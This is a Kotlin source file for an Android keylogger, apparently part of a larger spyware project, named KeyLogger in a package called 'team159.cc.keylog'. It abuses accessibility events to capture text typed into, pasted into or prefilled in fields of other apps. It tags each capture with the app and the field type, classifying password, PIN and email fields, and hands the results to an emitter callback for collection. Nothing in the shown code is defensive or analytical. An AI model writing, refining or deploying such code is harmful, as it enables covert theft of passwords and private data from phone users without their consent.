package team159.cc.keylog

import android.graphics.Rect
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.text.InputType
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

object KeyLogger {

    private data class Session(
        val pkg: String,
        val field: String,
        var text: String,
        var runnable: Runnable? = null,
    )

    private val handler = Handler(Looper.getMainLooper())
    private val sessions = mutableMapOf<String, Session>()
    private const val DEBOUNCE_MS = 1500L

    // Fix 3: tracks the last text emitted by handleFocused for dedup in the debounce callback
    private var lastFocusedEmit: Triple<String, String, Long>? = null

    @Volatile private var emitter: ((pkg: String, field: String, text: String) -> Unit)? = null

    fun init(fn: (pkg: String, field: String, text: String) -> Unit) {
        emitter = fn
    }

    fun onEvent(event: AccessibilityEvent) {
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> handleTextChanged(event)
            AccessibilityEvent.TYPE_VIEW_FOCUSED      -> handleFocused(event)
            else -> return
        }
    }

    private fun handleTextChanged(event: AccessibilityEvent) {
        val node = event.source ?: return
        try {
            val pkg = event.packageName?.toString() ?: return
            if (pkg == "android" || pkg == "team159.app") return

            // Fix 1: Build a stable key from non-identity-based node properties
            val className = node.className?.toString() ?: event.className?.toString() ?: "unknown"
            val rawViewId = node.viewIdResourceName?.takeIf { it.isNotEmpty() }
            val stableId = if (rawViewId != null) rawViewId else {
                val rect = Rect()
                node.getBoundsInScreen(rect)
                "${rect.left},${rect.top},${rect.right},${rect.bottom}"
            }
            val key = "$pkg/$className/$stableId"

            // event.text может быть пустым — берём fallback из node.text
            val currentText = event.text.joinToString("") { it.toString() }
                .ifEmpty { node.text?.toString() ?: "" }

            // Fix 2: When text becomes empty, cancel pending runnable and remove session
            if (currentText.isEmpty()) {
                sessions[key]?.runnable?.let { handler.removeCallbacks(it) }
                sessions.remove(key)
                return
            }

            val fieldHint = (node.hintText?.toString()?.takeIf { it.isNotEmpty() }
                ?: node.contentDescription?.toString()?.takeIf { it.isNotEmpty() }
                ?: describeInputType(node.inputType))
                .take(80)

            val existing = sessions[key]
            if (existing != null) {
                existing.runnable?.let { handler.removeCallbacks(it) }
                existing.text = currentText
            } else {
                sessions[key] = Session(pkg, fieldHint, currentText)
            }

            val session = sessions[key]!!
            val runnable = Runnable {
                val t = session.text
                if (t.isNotEmpty()) {
                    // Fix 3: Skip if handleFocused already sent this text within 2 s
                    val focused = lastFocusedEmit
                    val isDuplicate = focused != null &&
                        focused.first == key &&
                        focused.second == t &&
                        (SystemClock.elapsedRealtime() - focused.third) < 2000L
                    if (!isDuplicate) try { emitter?.invoke(session.pkg, session.field, t) } catch (_: Exception) {}
                }
                sessions.remove(key)
            }
            session.runnable = runnable
            handler.postDelayed(runnable, DEBOUNCE_MS)
        } finally {
            @Suppress("DEPRECATION")
            node.recycle()
        }
    }

    // Захватываем содержимое поля в момент получения фокуса (предзаполненные поля,
    // вставка из буфера, поля с текстом до взаимодействия пользователя).
    private fun handleFocused(event: AccessibilityEvent) {
        val node = event.source ?: return
        try {
            val pkg = event.packageName?.toString() ?: return
            if (pkg == "android" || pkg == "team159.app") return
            if (node.inputType == 0) return  // не поле ввода

            val text = node.text?.toString()?.takeIf { it.isNotEmpty() } ?: return

            val fieldHint = (node.hintText?.toString()?.takeIf { it.isNotEmpty() }
                ?: node.contentDescription?.toString()?.takeIf { it.isNotEmpty() }
                ?: describeInputType(node.inputType))
                .take(80)

            // Fix 3: Compute stable key to record the emit for dedup in the debounce callback
            val className = node.className?.toString() ?: event.className?.toString() ?: "unknown"
            val rawViewId = node.viewIdResourceName?.takeIf { it.isNotEmpty() }
            val stableId = if (rawViewId != null) rawViewId else {
                val rect = Rect()
                node.getBoundsInScreen(rect)
                "${rect.left},${rect.top},${rect.right},${rect.bottom}"
            }
            val focusKey = "$pkg/$className/$stableId"

            try { emitter?.invoke(pkg, fieldHint, text) } catch (_: Exception) {}
            lastFocusedEmit = Triple(focusKey, text, SystemClock.elapsedRealtime())
        } finally {
            @Suppress("DEPRECATION")
            node.recycle()
        }
    }

    private fun describeInputType(type: Int): String {
        val cls = type and InputType.TYPE_MASK_CLASS
        val variation = type and InputType.TYPE_MASK_VARIATION
        if (cls == InputType.TYPE_CLASS_TEXT) {
            return when (variation) {
                InputType.TYPE_TEXT_VARIATION_PASSWORD,
                InputType.TYPE_TEXT_VARIATION_VISIBLE_PASSWORD,
                InputType.TYPE_TEXT_VARIATION_WEB_PASSWORD -> "password"
                InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS,
                InputType.TYPE_TEXT_VARIATION_WEB_EMAIL_ADDRESS -> "email"
                else -> "text"
            }
        }
        return when (cls) {
            InputType.TYPE_CLASS_NUMBER -> if (variation == InputType.TYPE_NUMBER_VARIATION_PASSWORD) "pin" else "number"
            InputType.TYPE_CLASS_PHONE -> "phone"
            InputType.TYPE_CLASS_DATETIME -> "datetime"
            else -> "field"
        }
    }
}
